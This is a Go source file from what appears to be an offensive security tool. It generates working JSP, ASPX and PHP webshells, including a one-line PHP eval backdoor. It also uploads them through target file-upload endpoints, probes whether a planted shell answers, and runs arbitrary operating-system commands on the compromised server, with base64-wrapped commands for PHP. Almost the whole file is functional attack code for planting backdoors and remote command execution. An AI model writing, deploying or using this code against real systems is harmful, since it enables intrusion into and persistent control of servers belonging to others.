package webshell

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"time"
)

// ---------------------------------------------------------------- Webshell

// ShellPayload is a generated webshell. Password and Key are never serialized:
// a payload may be logged or returned by an API by accident, and the secret must
// not travel with it.
type ShellPayload struct {
	Type     string `json:"type"`
	Protocol string `json:"protocol"`
	Password string `json:"-"`
	Key      []byte `json:"-"`
	// PrevKey 是密钥轮换过渡期内仍可解封响应的旧通信密钥。新请求一律用 Key
	// 加密；只有解码响应时才把它作为候选一起试，避免轮换瞬间在途的旧密钥
	// 回执被误判为认证失败。退出过渡期后调用方清空它，旧密钥随即失效。
	PrevKey    []byte `json:"-"`
	Carrier    string `json:"carrier"`
	KeyVersion int    `json:"key_version"`
	Filename   string `json:"filename"`
	Content    string `json:"-"`
	Marker     string `json:"marker"`
	SHA256     string `json:"sha256"`
	// Build is the random build id baked into PHP/JSP payload sidecar names.
	// It is never sent to clients; cleanup code uses it to remove temp files.
	Build string `json:"-"`
}

// BuildShellPayload renders a legacy (cleartext-parameter) webshell of the
// requested type. Legacy shells put the password and command in the same
// request; prefer BuildShellPayloadV2 for anything new. An empty password is
// rejected instead of falling back to a well-known default.
func BuildShellPayload(shellType, password string) (ShellPayload, error) {
	shellType = strings.ToLower(strings.TrimSpace(shellType))
	password = strings.TrimSpace(password)
	if password == "" {
		return ShellPayload{}, fmt.Errorf("旧版 webshell 口令不能为空；请改用加密 v2 协议")
	}
	escJSP := strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(password)
	escPHP := strings.NewReplacer(`\`, `\\`, `'`, `\'`).Replace(password)
	switch shellType {
	case "jsp":
		return finalizeShellPayload(ShellPayload{
			Type:     "jsp",
			Protocol: ShellProtocolLegacy,
			Password: password,
			Filename: "shell.jsp",
			Content:  "<%@ page import=\"java.io.*\" %>\n<%\n  String pwd = request.getParameter(\"pwd\");\n  String cmd = request.getParameter(\"cmd\");\n  if (pwd != null && pwd.equals(\"" + escJSP + "\") && cmd != null) {\n    String os = System.getProperty(\"os.name\", \"\").toLowerCase();\n    Process pr = os.contains(\"win\") ? Runtime.getRuntime().exec(new String[]{ \"cmd.exe\", \"/c\", cmd }) : Runtime.getRuntime().exec(new String[]{ \"/bin/sh\", \"-c\", cmd });\n    BufferedReader br = new BufferedReader(new InputStreamReader(pr.getInputStream()));\n    String l; while ((l = br.readLine()) != null) out.println(l);\n  } else { out.println(\"usage\"); }\n%>",
			Marker:   "usage",
		}), nil
	case "aspx":
		return finalizeShellPayload(ShellPayload{
			Type:     "aspx",
			Protocol: ShellProtocolLegacy,
			Password: password,
			Filename: "shell.aspx",
			Content:  "<%@ Page Language=\"C#\" %>\n<%\n  string pwd = Request.Form[\"pwd\"] ?? Request.QueryString[\"pwd\"];\n  string cmd = Request.Form[\"cmd\"] ?? Request.QueryString[\"cmd\"];\n  if (pwd == \"" + escJSP + "\" && !string.IsNullOrEmpty(cmd)) {\n    System.Diagnostics.Process p = new System.Diagnostics.Process();\n    bool win = Environment.OSVersion.Platform == System.PlatformID.Win32NT;\n    p.StartInfo.FileName = win ? \"cmd.exe\" : \"/bin/sh\";\n    p.StartInfo.Arguments = win ? (\"/c \" + cmd) : (\"-c \\\"\" + cmd.Replace(\"\\\"\", \"\\\\\\\"\") + \"\\\"\");\n    p.StartInfo.UseShellExecute = false; p.StartInfo.RedirectStandardOutput = true; p.StartInfo.RedirectStandardError = true;\n    p.Start(); Response.Write(p.StandardOutput.ReadToEnd()); Response.Write(p.StandardError.ReadToEnd());\n  } else { Response.Write(\"usage\"); }\n%>",
			Marker:   "usage",
		}), nil
	default:
		return finalizeShellPayload(ShellPayload{
			Type:     "php",
			Protocol: ShellProtocolLegacy,
			Password: password,
			Filename: "shell.php",
			Content:  "<?php @eval($_POST['" + escPHP + "']); ?>",
			Marker:   "usage",
		}), nil
	}
}

// WrapShellCommand adapts an OS command to the shell's execution context. PHP
// payloads built here are eval-style, so commands must be valid PHP code;
// JSP/ASPX shells execute the command string directly.
func WrapShellCommand(shellType, command string) string {
	if strings.EqualFold(strings.TrimSpace(shellType), "php") {
		return "@system(base64_decode('" + base64.StdEncoding.EncodeToString([]byte(command)) + "'));"
	}
	return command
}

// ShellRequest builds the request that runs one command through a webshell.
func (p ShellPayload) ShellRequest(shellURL, command string) DeepRequest {
	form := url.Values{}
	switch p.Type {
	case "jsp":
		form.Set("pwd", p.Password)
		form.Set("cmd", command)
	case "aspx":
		form.Set("pwd", p.Password)
		form.Set("cmd", command)
	default:
		form.Set(p.Password, command)
	}
	return DeepRequest{
		Method:   http.MethodPost,
		URL:      shellURL,
		Body:     form.Encode(),
		BodyType: "form",
		Headers:  map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
	}
}

// UploadResult reports the outcome of a webshell upload attempt.
type UploadResult struct {
	StatusCode int
	Response   string
	Success    bool
	Note       string
}

// normalizeUploadURL pins a bare origin (http://host:port) to "/". Through an
// HTTP proxy the origin-form request line becomes absolute-form; servers that
// route by path (openresty, most upload scripts) then answer the index page
// with 200 while never running the upload handler.
func normalizeUploadURL(raw string) string {
	raw = strings.TrimSpace(raw)
	u, err := url.Parse(raw)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return raw
	}
	if u.Path == "" {
		u.Path = "/"
	}
	return u.String()
}

// UploadWebshell posts a webshell to an upload endpoint. When fieldName is
// empty the file is sent as the raw request body.
func UploadWebshell(ctx context.Context, c *DeepClient, uploadURL, fieldName, fileName string, content []byte, extra map[string]string, headers map[string]string) UploadResult {
	res := UploadResult{}
	if strings.TrimSpace(uploadURL) == "" {
		res.Note = "缺少上传地址"
		return res
	}
	uploadURL = normalizeUploadURL(uploadURL)
	var body io.Reader
	reqHeaders := map[string]string{}
	for k, v := range headers {
		reqHeaders[k] = v
	}
	if fieldName == "" {
		body = bytes.NewReader(content)
		if reqHeaders["Content-Type"] == "" {
			reqHeaders["Content-Type"] = "application/octet-stream"
		}
	} else {
		var buf bytes.Buffer
		mw := multipart.NewWriter(&buf)
		for k, v := range extra {
			_ = mw.WriteField(k, v)
		}
		if fileName == "" {
			fileName = "shell.php"
		}
		fw, err := mw.CreateFormFile(fieldName, fileName)
		if err != nil {
			res.Note = "构造上传请求失败: " + err.Error()
			return res
		}
		if _, err := fw.Write(content); err != nil {
			res.Note = "写入上传内容失败: " + err.Error()
			return res
		}
		if err := mw.Close(); err != nil {
			res.Note = "构造上传请求失败: " + err.Error()
			return res
		}
		body = &buf
		reqHeaders["Content-Type"] = mw.FormDataContentType()
	}
	resp := c.Do(ctx, DeepRequest{Method: http.MethodPost, URL: uploadURL, Headers: reqHeaders, Body: bodyString(body), Timeout: 20 * time.Second})
	res.StatusCode = resp.StatusCode
	res.Response = resp.Body
	if resp.Error != "" {
		res.Note = resp.Error
		return res
	}
	res.Success = resp.StatusCode >= 200 && resp.StatusCode < 300
	if !res.Success {
		res.Note = fmt.Sprintf("上传返回 HTTP %d", resp.StatusCode)
	}
	return res
}

// bodyString reads a request body that was built in memory. The multipart and
// raw paths never exceed a few hundred kilobytes.
func bodyString(r io.Reader) string {
	if r == nil {
		return ""
	}
	buf, _ := io.ReadAll(r)
	return string(buf)
}

// CheckShellAlive reports whether a deployed webshell answers commands.
func CheckShellAlive(ctx context.Context, c *DeepClient, shellURL string, payload ShellPayload) (bool, string) {
	if payload.Protocol == ShellProtocolV2 {
		return checkShellAliveV2(ctx, c, shellURL, payload)
	}
	marker := "jw_alive_" + strconv.FormatInt(time.Now().UnixNano(), 36)
	resp := c.Do(ctx, payload.ShellRequest(shellURL, WrapShellCommand(payload.Type, "echo "+marker)))
	if resp.Error != "" {
		return false, resp.Error
	}
	if resp.StatusCode >= 200 && resp.StatusCode < 400 {
		if strings.Contains(resp.Body, marker) {
			return true, "命令回显正常"
		}
		// A shell rebuilt from its URL and password carries no marker, and an
		// empty marker is contained in every body: without this guard any
		// 2xx page reads as an accessible shell.
		if payload.Marker != "" && strings.Contains(resp.Body, payload.Marker) {
			return true, "shell 可访问（未确认命令回显）"
		}
		return false, fmt.Sprintf("HTTP %d 响应中未见命令回显", resp.StatusCode)
	}
	return false, fmt.Sprintf("HTTP %d", resp.StatusCode)
}

// RunShellCommand runs one command through a webshell and returns its output.
func RunShellCommand(ctx context.Context, c *DeepClient, shellURL string, payload ShellPayload, command string) (string, error) {
	if strings.TrimSpace(command) == "" {
		return "", fmt.Errorf("命令不能为空")
	}
	if payload.Protocol == ShellProtocolV2 {
		return runShellCommandV2(ctx, c, shellURL, payload, command)
	}
	resp := c.Do(ctx, payload.ShellRequest(shellURL, WrapShellCommand(payload.Type, command)))
	if resp.Error != "" {
		return "", resp.transportErr()
	}
	if resp.StatusCode >= 400 {
		return resp.Body, fmt.Errorf("shell 返回 HTTP %d", resp.StatusCode)
	}
	return resp.Body, nil
}
